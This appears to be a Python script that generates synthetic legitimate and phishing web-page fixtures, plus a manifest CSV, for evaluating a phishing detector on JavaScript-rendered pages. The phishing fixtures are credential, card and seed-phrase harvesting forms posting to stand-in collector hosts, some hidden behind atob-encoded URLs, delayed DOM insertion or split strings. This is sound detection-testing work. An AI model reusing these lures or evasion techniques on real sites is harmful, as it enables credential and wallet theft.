"""Build reproducible controlled evaluation dataset for Phase D Dynamic Rendering.

Writes inert synthetic HTML/JS fixtures under experiments/phase_d_dynamic_rendering/fixtures/
(reusing existing project fixtures by reference where applicable) and generates
experiments/phase_d_dynamic_rendering/dataset_manifest.csv.

Strict hygiene:
- Zero duplicate URLs or registered domains among primary evaluation pages.
- Zero overlap with training/eval corpora (phiusiil_pages.csv.gz, urls.csv.gz).
- Unreliable / error / SSRF / timeout cases tagged separately as diagnostic_excluded.
"""
from __future__ import annotations

import csv
import gzip
import shutil
import sys
from pathlib import Path

import pandas as pd

ROOT = Path(__file__).resolve().parent.parent.parent
sys.path.insert(0, str(ROOT / "2 Source Code" / "phishora_ai"))

from phishora.url_utils import registered_domain

PHASE_D_DIR = Path(__file__).resolve().parent
FIXTURES_DIR = PHASE_D_DIR / "fixtures"
STATIC_DIR = FIXTURES_DIR / "static"

DEMO_PAGES = ROOT / "2 Source Code" / "phishora_ai" / "demo_site" / "pages"
PHASE3_FIXTURES = ROOT / "experiments" / "phase_3" / "dynamic_rendering" / "fixtures"


STATIC_FILES: dict[str, str] = {
    "legit_react_bundle.js": """
(function () {
  var root = document.getElementById("root");
  if (!root) return;
  root.innerHTML = [
    '<header><img src="/static/img1.svg" alt="Logo"><nav>',
    '<a href="/platform">Platform</a><a href="/solutions">Solutions</a>',
    '<a href="/pricing">Pricing</a><a href="/docs">Docs</a><a href="/blog">Blog</a>',
    '</nav></header>',
    '<main><h1>Meridian Cloud Observability</h1>',
    '<p>Real-time distributed tracing, OpenTelemetry metrics, and log search for engineering teams.</p>',
    '<img src="/static/img2.svg" alt="Dashboard"><img src="/static/img3.svg" alt="Architecture">',
    '<a href="/customers">Case Studies</a><a href="/status">System Status</a>',
    '<a href="https://github.com/meridian-obs">GitHub</a>',
    '<a href="https://linkedin.com/company/meridian-obs">LinkedIn</a>',
    '<a href="https://twitter.com/meridian_obs">Twitter</a>',
    '</main><footer><a href="/privacy">Privacy</a><a href="/terms">Terms</a>',
    '<p>Copyright 2026 Meridian Cloud Labs Inc.</p></footer>'
  ].join('');
})();
""".strip(),
    "legit_angular_app.js": """
(function () {
  var host = document.querySelector("app-root");
  if (!host) return;
  host.innerHTML = [
    '<header><img src="/static/img1.svg" alt="Crest"><nav>',
    '<a href="/undergraduate">Undergraduate</a><a href="/graduate">Graduate</a>',
    '<a href="/faculty">Faculty Directory</a><a href="/research">Research Centers</a>',
    '<a href="/admissions">Admissions</a><a href="/campus-life">Campus Life</a>',
    '</nav></header><main><h1>Westbridge Institute of Technology</h1>',
    '<p>Explore academic degree programs, open courseware, and departmental seminars.</p>',
    '<img src="/static/img2.svg" alt="Library"><img src="/static/img3.svg" alt="Lab">',
    '<a href="https://youtube.com/westbridge">YouTube</a>',
    '<a href="https://linkedin.com/school/westbridge">LinkedIn</a>',
    '<a href="https://facebook.com/westbridge">Facebook</a>',
    '</main><footer><p>Copyright 2026 Westbridge Institute. All rights reserved.</p></footer>'
  ].join('');
})();
""".strip(),
    "phish_bank_bundle.js": """
(function () {
  var el = document.getElementById("app");
  if (!el) return;
  var actionTarget = atob("aHR0cDovL2V4ZmlsLWNvbGxlY3QtdmF1bHQudGsvY2FwdHVyZS5waHA=");
  el.innerHTML = [
    '<h2>Account Security Notice: Immediate Verification Needed</h2>',
    '<p>Your banking account and credit card access has been temporarily suspended pending wallet confirmation.</p>',
    '<form action="' + actionTarget + '" method="POST">',
    '<input type="hidden" name="session_ref" value="88412">',
    '<label>Online Banking ID</label><input type="text" name="uid">',
    '<label>Password / PIN</label><input type="password" name="pwd">',
    '<button type="submit">Verify Banking Account</button></form>'
  ].join('');
})();
""".strip(),
    "img1.svg": '<svg xmlns="http://www.w3.org/2000/svg" width="32" height="32"><rect width="32" height="32" fill="#2563eb"/></svg>',
    "img2.svg": '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="32"><rect width="64" height="32" fill="#0f766e"/></svg>',
    "img3.svg": '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="32"><rect width="64" height="32" fill="#475569"/></svg>',
    "style.css": "body{font-family:sans-serif;margin:0;padding:20px;}",
}


GENERATED_HTML: dict[str, str] = {
    # --- Static Legitimate (4 new + 2 reused = 6) ---
    "static_legit_news_article.html": """<!DOCTYPE html>
<html lang="en"><head>
<meta charset="utf-8"><title>Pacific Newsroom - Regional Grid Storage Report</title>
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<meta name="description" content="Independent energy infrastructure reporting from Pacific Newsroom.">
<meta name="robots" content="index,follow">
<link rel="icon" href="/static/img1.svg"><link rel="stylesheet" href="/static/style.css">
</head><body>
<header><img src="/static/img1.svg" alt="Logo"><nav>
<a href="/news">News</a><a href="/energy">Energy</a><a href="/climate">Climate</a><a href="/markets">Markets</a><a href="/about">About</a>
</nav></header>
<main><h1>Regional Grid Battery Deployment Reaches New Milestone</h1>
<img src="/static/img2.svg" alt="Substation"><img src="/static/img3.svg" alt="Chart">
<p>Public utilities across the coastal corridor commissioned 1.8 GW of utility-scale battery storage this quarter.</p>
<a href="/authors/j-miller">Reporter Profile</a><a href="/archives/2026">Archives</a>
<a href="https://twitter.com/pacificnews">Twitter</a><a href="https://linkedin.com/company/pacificnews">LinkedIn</a>
</main><footer><a href="/contact">Contact</a><a href="/ethics">Editorial Policy</a><p>Copyright 2026 Pacific Newsroom.</p></footer>
</body></html>""",

    "static_legit_dev_docs.html": """<!DOCTYPE html>
<html lang="en"><head>
<meta charset="utf-8"><title>VectorDB Docs - Getting Started Guide</title>
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<meta name="description" content="Official VectorDB reference manual, SDK examples, and API guide.">
<meta name="robots" content="index,follow">
<link rel="icon" href="/static/img1.svg"><link rel="stylesheet" href="/static/style.css">
</head><body>
<nav><img src="/static/img1.svg" alt="Docs Logo">
<a href="/docs/install">Install</a><a href="/docs/quickstart">Quickstart</a><a href="/docs/python">Python SDK</a>
<a href="/docs/sql">Query Syntax</a><a href="/docs/changelog">Changelog</a><a href="/docs/community">Community</a>
</nav><main><h1>Quickstart Installation</h1>
<img src="/static/img2.svg" alt="Pipeline">
<p>Install the client library, configure connection pooling, and run your first similarity search locally.</p>
<a href="https://github.com/vectordb-oss">GitHub</a><a href="https://youtube.com/vectordb">YouTube</a>
</main><footer><a href="/license">Apache 2.0 License</a><p>Copyright 2026 VectorDB Contributors.</p></footer>
</body></html>""",

    "static_legit_corporate_home.html": """<!DOCTYPE html>
<html lang="en"><head>
<meta charset="utf-8"><title>Alpine Manufacturing - Precision Industrial Components</title>
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<meta name="description" content="ISO-9001 CNC machining and aerospace turbine components by Alpine Manufacturing.">
<meta name="robots" content="index,follow">
<link rel="icon" href="/static/img1.svg"><link rel="stylesheet" href="/static/style.css">
</head><body>
<header><img src="/static/img1.svg" alt="Alpine"><nav>
<a href="/capabilities">Capabilities</a><a href="/quality">Quality</a><a href="/industries">Industries</a><a href="/careers">Careers</a><a href="/rfq">Request Quote</a>
</nav></header>
<main><h1>Precision CNC &amp; Aerospace Manufacturing</h1>
<img src="/static/img2.svg" alt="Floor"><img src="/static/img3.svg" alt="Parts">
<p>Delivering tolerances within 5 microns for medical devices and clean-energy hardware since 1998.</p>
<a href="/certifications">ISO Certifications</a><a href="/sustainability">Sustainability</a>
<a href="https://linkedin.com/company/alpine-mfg">LinkedIn</a><a href="https://facebook.com/alpinemfg">Facebook</a>
</main><footer><p>Copyright 2026 Alpine Manufacturing Group.</p></footer>
</body></html>""",

    "static_legit_university_dept.html": """<!DOCTYPE html>
<html lang="en"><head>
<meta charset="utf-8"><title>Cascade University - Department of Computer Science</title>
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<meta name="description" content="Undergraduate and PhD research in systems, machine learning, and security at Cascade University.">
<meta name="robots" content="index,follow">
<link rel="icon" href="/static/img1.svg"><link rel="stylesheet" href="/static/style.css">
</head><body>
<header><img src="/static/img1.svg" alt="University Seal"><nav>
<a href="/people">People</a><a href="/courses">Courses</a><a href="/labs">Research Labs</a><a href="/colloquia">Colloquia</a><a href="/apply">Apply</a>
</nav></header>
<main><h1>Department of Computer Science</h1>
<img src="/static/img2.svg" alt="Hall"><img src="/static/img3.svg" alt="Students">
<p>Weekly security reading group meets Thursdays at 14:00 in Turing Hall Room 204.</p>
<a href="/publications">Publications</a><a href="/library">Science Library</a>
<a href="https://twitter.com/cascade_cs">Twitter</a><a href="https://youtube.com/cascadecs">YouTube</a>
</main><footer><a href="/accessibility">Accessibility</a><p>Copyright 2026 Cascade University.</p></footer>
</body></html>""",

    # --- JS-Heavy Legitimate (6 new + 2 reused = 8) ---
    "spa_legit_ext_bundle_react.html": """<!DOCTYPE html>
<html lang="en"><head>
<meta charset="utf-8"><title>Meridian Cloud Observability</title>
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<meta name="description" content="Meridian Cloud distributed tracing and telemetry workspace.">
<link rel="icon" href="/static/img1.svg"><link rel="stylesheet" href="/static/style.css">
</head><body>
<noscript>Please enable JavaScript to view the Meridian Cloud console.</noscript>
<div id="root"></div>
<script src="/static/legit_react_bundle.js"></script>
</body></html>""",

    "spa_legit_nextjs_storefront.html": """<!DOCTYPE html>
<html lang="en"><head>
<meta charset="utf-8"><title>Veridian Bookshop - Independent Literature &amp; Essays</title>
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<meta name="description" content="Curated independent books, zines, and literary journals from Veridian Bookshop.">
<link rel="icon" href="/static/img1.svg"><link rel="stylesheet" href="/static/style.css">
</head><body>
<div id="__next"></div>
<script>
document.getElementById("__next").innerHTML = `
  <header><img src="/static/img1.svg" alt="Veridian"><nav>
    <a href="/fiction">Fiction</a><a href="/nonfiction">Non-Fiction</a>
    <a href="/staff-picks">Staff Picks</a><a href="/events">Author Events</a><a href="/about">Our Story</a>
  </nav></header>
  <main>
    <h1>Spring Reading Recommendations</h1>
    <img src="/static/img2.svg" alt="Book 1"><img src="/static/img3.svg" alt="Book 2">
    <p>Visit our storefront in Portland or browse weekly curated literary collections online.</p>
    <a href="/gift-cards">Gift Cards</a><a href="/newsletter">Newsletter</a>
    <a href="https://instagram.com/veridianbooks">Instagram</a><a href="https://twitter.com/veridianbooks">Twitter</a>
  </main>
  <footer><a href="/shipping">Shipping Info</a><p>Copyright 2026 Veridian Bookshop LLC.</p></footer>
`;
</script></body></html>""",

    "spa_legit_angular_admissions.html": """<!DOCTYPE html>
<html lang="en"><head>
<meta charset="utf-8"><title>Westbridge Institute of Technology</title>
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<meta name="description" content="Westbridge Institute admissions, engineering programs, and faculty directory.">
<link rel="icon" href="/static/img1.svg"><link rel="stylesheet" href="/static/style.css">
</head><body>
<app-root></app-root>
<script src="/static/legit_angular_app.js"></script>
</body></html>""",

    "csr_login_legit_sso.html": """<!DOCTYPE html>
<html lang="en"><head>
<meta charset="utf-8"><title>Northbridge Workspace - Employee Sign In</title>
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<meta name="description" content="Sign in to your Northbridge Workspace enterprise tenant.">
<link rel="icon" href="/static/img1.svg"><link rel="stylesheet" href="/static/style.css">
</head><body>
<noscript>JavaScript is required for Single Sign-On authentication.</noscript>
<div id="app"></div>
<script>
document.getElementById("app").innerHTML = `
  <header><img src="/static/img1.svg" alt="Northbridge">
    <nav><a href="/help">Help Center</a><a href="/status">System Status</a><a href="/security">Security Docs</a></nav>
  </header>
  <main>
    <img src="/static/img2.svg" alt="Workspace">
    <h1>Sign in to Northbridge Workspace</h1>
    <form action="/sso/authenticate" method="POST">
      <label>Work Email</label><input type="email" name="email">
      <label>Password</label><input type="password" name="password">
      <button type="submit">Continue with SSO</button>
    </form>
    <a href="/reset">Forgot password?</a><a href="/privacy">Privacy</a>
    <a href="https://linkedin.com/company/northbridge">LinkedIn</a><a href="https://github.com/northbridge">GitHub</a>
  </main>
  <footer><p>Copyright 2026 Northbridge Cloud Systems.</p></footer>
`;
</script></body></html>""",

    "delayed_dom_legit_portal.html": """<!DOCTYPE html>
<html lang="en"><head>
<meta charset="utf-8"><title>Brightpath Student Services</title>
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<meta name="description" content="Brightpath academic calendar, advising, and course enrollment portal.">
<link rel="icon" href="/static/img1.svg"><link rel="stylesheet" href="/static/style.css">
</head><body>
<div id="root"><p>Loading student services...</p></div>
<script>
setTimeout(function () {
  document.getElementById("root").innerHTML = `
    <header><img src="/static/img1.svg" alt="Brightpath"><nav>
      <a href="/calendar">Academic Calendar</a><a href="/courses">Courses</a>
      <a href="/advising">Advising</a><a href="/aid">Financial Aid</a><a href="/directory">Directory</a>
    </nav></header>
    <main>
      <h1>Fall Semester Course Registration Open</h1>
      <img src="/static/img2.svg" alt="Campus"><img src="/static/img3.svg" alt="Advising">
      <p>Review degree audit milestones and book advising office hours directly from your dashboard.</p>
      <a href="https://facebook.com/brightpath">Facebook</a><a href="https://twitter.com/brightpath">Twitter</a>
    </main>
    <footer><a href="/privacy">Privacy Policy</a><p>Copyright 2026 Brightpath Education.</p></footer>
  `;
}, 350);
</script></body></html>""",

    "js_redirect_legit_target.html": """<!DOCTYPE html>
<html lang="en"><head>
<meta charset="utf-8"><title>Harbor Civic Archive - Overview</title>
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<meta name="description" content="Digital collections and municipal maps from Harbor Civic Archive.">
<link rel="icon" href="/static/img1.svg"><link rel="stylesheet" href="/static/style.css">
</head><body>
<header><img src="/static/img1.svg" alt="Harbor Archive"><nav>
<a href="/collections">Collections</a><a href="/maps">Historic Maps</a><a href="/visit">Visit</a><a href="/donate">Donate</a>
</nav></header>
<main><h1>Harbor Civic Historical Archive</h1>
<img src="/static/img2.svg" alt="Reading Room"><img src="/static/img3.svg" alt="Map Collection">
<p>Browse digitized maritime photographs, census records, and civic ledgers from 1880 to 1980.</p>
<a href="https://instagram.com/harborarchive">Instagram</a><a href="https://youtube.com/harborarchive">YouTube</a>
</main><footer><a href="/terms">Terms of Use</a><p>Copyright 2026 Harbor Civic Archive.</p></footer>
</body></html>""",

    "js_redirect_legit_locale.html": """<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8"><title>Harbor Civic Archive</title></head>
<body><div id="app">Redirecting to localized edition...</div>
<script>window.location.replace("/en/overview.html");</script>
</body></html>""",

    # --- Static Phishing (3 new + 3 reused = 6) ---
    "static_phish_crypto_wallet.html": """<!DOCTYPE html>
<html><head><title>MetaMask Wallet Recovery Alert - Restore Access</title></head>
<body>
<h2>Wallet Synchronization Error Detected</h2>
<p>Enter your 12-word recovery seed phrase and wallet password to unlock pending crypto transfers.</p>
<form action="http://seed-collector-relay.top/import.php" method="POST">
<input type="hidden" name="chain" value="eth-mainnet">
<label>Seed Phrase</label><input type="text" name="mnemonic">
<label>Wallet Password</label><input type="password" name="pwd">
<button type="submit">Unlock Wallet</button>
</form></body></html>""",

    "static_phish_bank_invoice.html": """<!DOCTYPE html>
<html><head><title>Urgent Wire Payment &amp; Debit Card Verification</title></head>
<body>
<h2>Banking Security Hold: Confirm Card Number &amp; CVV</h2>
<p>A payment invoice requires immediate online banking authentication before settlement.</p>
<form action="http://wire-verify-portal.cfd/submit" method="POST">
<input type="hidden" name="token" value="inv-442">
<label>Account Number</label><input type="text" name="acct">
<label>PIN / Password</label><input type="password" name="pin">
<button type="submit">Confirm Payment</button>
</form></body></html>""",

    "static_phish_webmail_expiry.html": """<!DOCTYPE html>
<html><head><title>Mailbox Quota Exceeded - Password Renewal</title></head>
<body>
<h2>Action Required: Your Webmail Password Expires Today</h2>
<p>Validate your mailbox credentials now to avoid message delivery interruption.</p>
<form action="http://mail-auth-collect.xyz/renew.php" method="POST">
<input type="hidden" name="redirect" value="mailbox">
<input type="text" name="email" placeholder="Email Address">
<input type="password" name="pass" placeholder="Current Password">
<button type="submit">Keep Current Password</button>
</form></body></html>""",

    # --- JS-Heavy / Evasive Phishing (7 new + 1 reused = 8) ---
    "js_phish_react_shell_login.html": """<!DOCTYPE html>
<html><head><title>Client Account Summary</title></head>
<body>
<noscript>You need to enable JavaScript to continue.</noscript>
<div id="root"></div>
<script>
document.getElementById("root").innerHTML = `
  <h2>Session Verification Required</h2>
  <p>Please sign in again to inspect your banking statement and billing alerts.</p>
  <form action="https://collect-auth-tokens.cfd/post" method="POST">
    <input type="hidden" name="src" value="react-drop">
    <input type="text" name="user" placeholder="Username">
    <input type="password" name="pass" placeholder="Password">
    <button type="submit">Verify Credentials</button>
  </form>
`;
</script></body></html>""",

    "js_phish_ext_bundle_bank.html": """<!DOCTYPE html>
<html><head><title>Customer Document Portal</title></head>
<body>
<div id="app"></div>
<script src="/static/phish_bank_bundle.js"></script>
</body></html>""",

    "js_phish_delayed_form.html": """<!DOCTYPE html>
<html><head><title>Shared Invoice Document Preview</title></head>
<body>
<div id="stage"><p>Preparing secure document preview, please wait...</p></div>
<script>
setTimeout(function () {
  document.getElementById("stage").innerHTML = `
    <h3>Document Access Locked - Re-enter Email Password</h3>
    <p>Confirm your account password to download the encrypted PDF invoice.</p>
    <form action="http://pdf-unlock-collector.tk/auth.php" method="POST">
      <input type="hidden" name="doc_id" value="9910">
      <input type="text" name="email" placeholder="Email">
      <input type="password" name="password" placeholder="Password">
      <button type="submit">Unlock Document</button>
    </form>
  `;
}, 350);
</script></body></html>""",

    "js_phish_dynamic_dom_builder.html": """<!DOCTYPE html>
<html><head><title>Workspace Notification</title></head>
<body>
<div id="mount"></div>
<script>
(function () {
  var m = document.getElementById("mount");
  var h = document.createElement("h2");
  h.textContent = "Identity Confirmation Required";
  var f = document.createElement("form");
  f.method = "POST";
  f.action = atob("aHR0cDovL2R5bi1jcmVkLWV4ZmlsLnh5ei9wb3N0LnBocA==");
  var hid = document.createElement("input");
  hid.type = "hidden"; hid.name = "flow"; hid.value = "dom";
  var u = document.createElement("input");
  u.type = "text"; u.name = "login";
  var p = document.createElement("input");
  p.type = "pass" + "word"; p.name = "secret";
  var b = document.createElement("button");
  b.type = "submit"; b.textContent = "Continue";
  f.appendChild(hid); f.appendChild(u); f.appendChild(p); f.appendChild(b);
  m.appendChild(h); m.appendChild(f);
})();
</script></body></html>""",

    "js_phish_csr_hash_router.html": """<!DOCTYPE html>
<html><head><title>Customer Support Desk</title></head>
<body>
<div id="app"></div>
<script>
(function () {
  if (!location.hash) location.hash = "#/verify";
  function renderRoute() {
    if (location.hash === "#/verify") {
      document.getElementById("app").innerHTML =
        '<h2>Billing &amp; Payment Verification</h2>' +
        '<p>Update your credit card and account password to prevent suspension.</p>' +
        '<form action="http://router-harvest.top/collect" method="POST">' +
        '<input type="hidden" name="route" value="verify">' +
        '<input type="text" name="card"><input type="password" name="pin">' +
        '<button type="submit">Confirm</button></form>';
    }
  }
  renderRoute();
})();
</script></body></html>""",

    "js_phish_redirect_target.html": """<!DOCTYPE html>
<html><head><title>Account Security Check - Urgent Login Required</title></head>
<body>
<h2>Confirm Your Identity Immediately</h2>
<p>Abnormal sign-in detected. Enter your banking username and password below.</p>
<form action="http://redir-exfil-c2.xyz/capture" method="POST">
<input type="hidden" name="hop" value="js">
<input type="text" name="u"><input type="password" name="p">
<button type="submit">Sign In</button>
</form></body></html>""",

    "js_phish_redirect_to_harvest.html": """<!DOCTYPE html>
<html><head><title>Loading...</title></head>
<body><p>Checking session state...</p>
<script>window.location.replace("/signin-verify.html");</script>
</body></html>""",

    "js_phish_crypto_modal.html": """<!DOCTYPE html>
<html><head><title>Airdrop Claim Portal</title></head>
<body>
<div id="__nuxt"></div>
<script>
document.getElementById("__nuxt").innerHTML = `
  <h2>Connect Bitcoin / Ethereum Wallet to Claim Airdrop</h2>
  <p>Verify wallet seed phrase and account password to receive token distribution.</p>
  <form action="https://seed-drain-relay.xyz/claim" method="POST">
    <input type="hidden" name="campaign" value="eth26">
    <input type="text" name="seed"><input type="password" name="pwd">
    <button type="submit">Claim Tokens</button>
  </form>
`;
</script></body></html>""",

    # --- Diagnostic / Edge Cases (excluded from F1/Acc, reported separately) ---
    "diag_http_403_waf.html": """<!DOCTYPE html>
<html><head><title>Just a moment...</title></head>
<body><h1>Checking your browser before accessing the site.</h1><p>Cloudflare Ray ID: test123</p></body></html>""",

    "diag_http_500_error.html": """<!DOCTYPE html>
<html><head><title>500 Internal Server Error</title></head>
<body><h1>Internal Server Error</h1></body></html>""",

    "diag_infinite_js_timeout.html": """<!DOCTYPE html>
<html><head><title>Busy Script Test</title></head>
<body><div id="root"></div><script>while(true){}</script></body></html>""",
}


DATASET_ROWS = [
    # Static Legitimate (6)
    ("static_legit_library", "static_legitimate", 0, "http://www.campuslibrary.org/", "2 Source Code/phishora_ai/demo_site/pages/library.html", "existing_demo_site", False, "Static legitimate library page"),
    ("static_legit_city_library", "static_legitimate", 0, "http://www.citypubliclib.org/", "experiments/phase_3/dynamic_rendering/fixtures/static_legitimate_library.html", "existing_phase3_fixture", False, "Static legitimate Phase 3 fixture"),
    ("static_legit_news_article", "static_legitimate", 0, "http://www.pacificnewsroom.org/energy/grid", "experiments/phase_d_dynamic_rendering/fixtures/static_legit_news_article.html", "phase_d_controlled", False, "Static journalism article"),
    ("static_legit_dev_docs", "static_legitimate", 0, "http://docs.vectordb-oss.org/quickstart", "experiments/phase_d_dynamic_rendering/fixtures/static_legit_dev_docs.html", "phase_d_controlled", False, "Static technical documentation"),
    ("static_legit_corporate_home", "static_legitimate", 0, "http://www.alpinemfg-group.com/", "experiments/phase_d_dynamic_rendering/fixtures/static_legit_corporate_home.html", "phase_d_controlled", False, "Static corporate homepage"),
    ("static_legit_university_dept", "static_legitimate", 0, "http://cs.cascade-univ.edu/", "experiments/phase_d_dynamic_rendering/fixtures/static_legit_university_dept.html", "phase_d_controlled", False, "Static university department homepage"),

    # JS-Heavy Legitimate (8)
    ("spa_legit_vue_dashboard", "js_legitimate", 0, "http://console.cloudanalytics-ops.io/", "experiments/phase_3/dynamic_rendering/fixtures/spa_legitimate_dashboard.html", "existing_phase3_fixture", False, "Vue #app mount inline hydration"),
    ("spa_legit_react_portal", "js_legitimate", 0, "http://portal.acmeuniv.edu/", "experiments/phase_3/dynamic_rendering/fixtures/spa_legitimate_portal.html", "existing_phase3_fixture", False, "React #root + noscript inline hydration"),
    ("spa_legit_ext_bundle_react", "js_legitimate", 0, "http://app.meridian-obs.io/", "experiments/phase_d_dynamic_rendering/fixtures/spa_legit_ext_bundle_react.html", "phase_d_controlled", True, "React #root hydrated by external /static/legit_react_bundle.js"),
    ("spa_legit_nextjs_storefront", "js_legitimate", 0, "http://shop.veridianbooks.com/", "experiments/phase_d_dynamic_rendering/fixtures/spa_legit_nextjs_storefront.html", "phase_d_controlled", False, "Next.js #__next shell hydration"),
    ("spa_legit_angular_admissions", "js_legitimate", 0, "http://www.westbridge-inst.edu/", "experiments/phase_d_dynamic_rendering/fixtures/spa_legit_angular_admissions.html", "phase_d_controlled", True, "Angular app-root hydrated by external /static/legit_angular_app.js"),
    ("csr_login_legit_sso", "js_legitimate", 0, "http://auth.northbridge-cloud.org/signin", "experiments/phase_d_dynamic_rendering/fixtures/csr_login_legit_sso.html", "phase_d_controlled", False, "Client-side rendered legitimate own-domain SSO login"),
    ("delayed_dom_legit_portal", "js_legitimate", 0, "http://my.brightpath-edu.org/", "experiments/phase_d_dynamic_rendering/fixtures/delayed_dom_legit_portal.html", "phase_d_controlled", False, "350ms setTimeout delayed DOM hydration"),
    ("js_redirect_legit_locale", "js_legitimate", 0, "http://www.harborarchive.org/", "experiments/phase_d_dynamic_rendering/fixtures/js_redirect_legit_locale.html", "phase_d_controlled", False, "Same-domain JS window.location.replace locale redirect"),

    # Static Phishing (6)
    ("static_phish_brand_login", "static_phishing", 1, "http://secure-paypa1-login.xyz/signin", "2 Source Code/phishora_ai/demo_site/pages/brand_login.html", "existing_demo_site", False, "Static brand lookalike login page"),
    ("static_phish_clean_url", "static_phishing", 1, "http://www.northwind-traders.com/support", "2 Source Code/phishora_ai/demo_site/pages/clean_url_bad_page.html", "existing_demo_site", False, "Clean URL compromised static phish page"),
    ("static_phish_account_alert", "static_phishing", 1, "http://account-verify-notice.net/alert", "experiments/phase_3/dynamic_rendering/fixtures/static_phishing_login.html", "existing_phase3_fixture", False, "Static Phase 3 phishing login"),
    ("static_phish_crypto_wallet", "static_phishing", 1, "http://wallet-sync-restore.top/unlock", "experiments/phase_d_dynamic_rendering/fixtures/static_phish_crypto_wallet.html", "phase_d_controlled", False, "Static crypto seed-phrase lure"),
    ("static_phish_bank_invoice", "static_phishing", 1, "http://wire-invoice-hold.cfd/pay", "experiments/phase_d_dynamic_rendering/fixtures/static_phish_bank_invoice.html", "phase_d_controlled", False, "Static banking/card lure over HTTP"),
    ("static_phish_webmail_expiry", "static_phishing", 1, "http://mail-quota-renewal.xyz/auth", "experiments/phase_d_dynamic_rendering/fixtures/static_phish_webmail_expiry.html", "phase_d_controlled", False, "Static webmail password renewal lure"),

    # JS-Heavy / Evasive Phishing (8)
    ("js_phish_obfuscated_docwrite", "js_phishing", 1, "http://account-verify-update.top/", "2 Source Code/phishora_ai/demo_site/pages/obfuscated.html", "existing_demo_site", False, "Obfuscated atob/eval script in demo_site"),
    ("js_phish_react_shell_login", "js_phishing", 1, "http://summary.client-portal-view.com/", "experiments/phase_d_dynamic_rendering/fixtures/js_phish_react_shell_login.html", "phase_d_controlled", False, "Empty React #root shell mounting credential form in JS"),
    ("js_phish_ext_bundle_bank", "js_phishing", 1, "http://docs.customer-portal-alert.net/", "experiments/phase_d_dynamic_rendering/fixtures/js_phish_ext_bundle_bank.html", "phase_d_controlled", True, "Empty #app shell loading external /static/phish_bank_bundle.js"),
    ("js_phish_delayed_form", "js_phishing", 1, "http://preview.shared-invoice-doc.info/", "experiments/phase_d_dynamic_rendering/fixtures/js_phish_delayed_form.html", "phase_d_controlled", False, "350ms setTimeout delayed password form insertion"),
    ("js_phish_dynamic_dom_builder", "js_phishing", 1, "http://notify.workspace-alert-check.org/", "experiments/phase_d_dynamic_rendering/fixtures/js_phish_dynamic_dom_builder.html", "phase_d_controlled", False, "document.createElement + atob dynamic password form without raw HTML tags"),
    ("js_phish_csr_hash_router", "js_phishing", 1, "http://desk.billing-support-help.net/", "experiments/phase_d_dynamic_rendering/fixtures/js_phish_csr_hash_router.html", "phase_d_controlled", False, "CSR hash router mounting billing credential harvester"),
    ("js_phish_redirect_to_harvest", "js_phishing", 1, "http://check.session-access-guard.com/", "experiments/phase_d_dynamic_rendering/fixtures/js_phish_redirect_to_harvest.html", "phase_d_controlled", False, "Decoy landing page with window.location.replace JS redirect to credential harvester"),
    ("js_phish_crypto_modal", "js_phishing", 1, "http://claim.airdrop-dist-event.xyz/", "experiments/phase_d_dynamic_rendering/fixtures/js_phish_crypto_modal.html", "phase_d_controlled", False, "Nuxt #__nuxt shell rendering seed-phrase harvest modal"),

    # Diagnostic / Unreliable / Blocked / Timeout (4 - excluded from binary classification metrics)
    ("diag_http_403_waf", "diagnostic_unreliable", -1, "http://waf-protected-example.org/", "experiments/phase_d_dynamic_rendering/fixtures/diag_http_403_waf.html", "phase_d_diagnostic", False, "HTTP 403 bot-challenge interstitial (reliability gate)"),
    ("diag_http_500_error", "diagnostic_unreliable", -1, "http://server-error-example.org/", "experiments/phase_d_dynamic_rendering/fixtures/diag_http_500_error.html", "phase_d_diagnostic", False, "HTTP 500 server error response (reliability gate)"),
    ("diag_ssrf_loopback_blocked", "diagnostic_unreliable", -1, "http://127.0.0.1/", "", "phase_d_diagnostic", False, "Loopback SSRF boundary check"),
    ("diag_infinite_js_timeout", "diagnostic_unreliable", -1, "http://infinite-loop-timeout.test/", "experiments/phase_d_dynamic_rendering/fixtures/diag_infinite_js_timeout.html", "phase_d_diagnostic", False, "Infinite JS while(true){} timeout / crash reliability check"),
]


def main():
    FIXTURES_DIR.mkdir(parents=True, exist_ok=True)
    STATIC_DIR.mkdir(parents=True, exist_ok=True)

    for fname, content in STATIC_FILES.items():
        (STATIC_DIR / fname).write_text(content + "\n", encoding="utf-8")
    for fname, content in GENERATED_HTML.items():
        (FIXTURES_DIR / fname).write_text(content + "\n", encoding="utf-8")

    # Verify domain uniqueness & zero leakage against canonical datasets
    primary_rows = [r for r in DATASET_ROWS if r[2] in (0, 1)]
    primary_urls = [r[3] for r in primary_rows]
    primary_rds = [registered_domain(r[3]) for r in primary_rows]
    assert len(primary_urls) == len(set(primary_urls)), "Duplicate URL in primary evaluation dataset!"
    assert len(primary_rds) == len(set(primary_rds)), "Duplicate registered domain in primary evaluation dataset!"

    canon_rds: set[str] = set()
    for p_gz in [
        ROOT / "2 Source Code" / "phishora_ai" / "data" / "processed" / "phiusiil_pages.csv.gz",
        ROOT / "2 Source Code" / "phishora_ai" / "data" / "processed" / "urls.csv.gz",
    ]:
        df_c = pd.read_csv(p_gz, usecols=["url"], nrows=None)
        canon_rds.update(df_c["url"].dropna().map(registered_domain).tolist())

    overlap = set(primary_rds) & canon_rds
    assert not overlap, f"Canonical dataset domain leakage detected: {overlap}"

    manifest_path = PHASE_D_DIR / "dataset_manifest.csv"
    with open(manifest_path, "w", newline="", encoding="utf-8") as fh:
        w = csv.writer(fh)
        w.writerow(["sample_id", "category", "label_phish", "url", "registered_domain", "fixture_path", "source", "has_external_js", "notes"])
        for sid, cat, lbl, url, fpath, src, ext_js, notes in DATASET_ROWS:
            if fpath:
                assert (ROOT / fpath).exists(), f"Missing fixture: {fpath}"
            w.writerow([sid, cat, lbl, url, registered_domain(url), fpath, src, ext_js, notes])

    print(f"Created {len(GENERATED_HTML)} HTML fixtures + {len(STATIC_FILES)} static assets in {FIXTURES_DIR}")
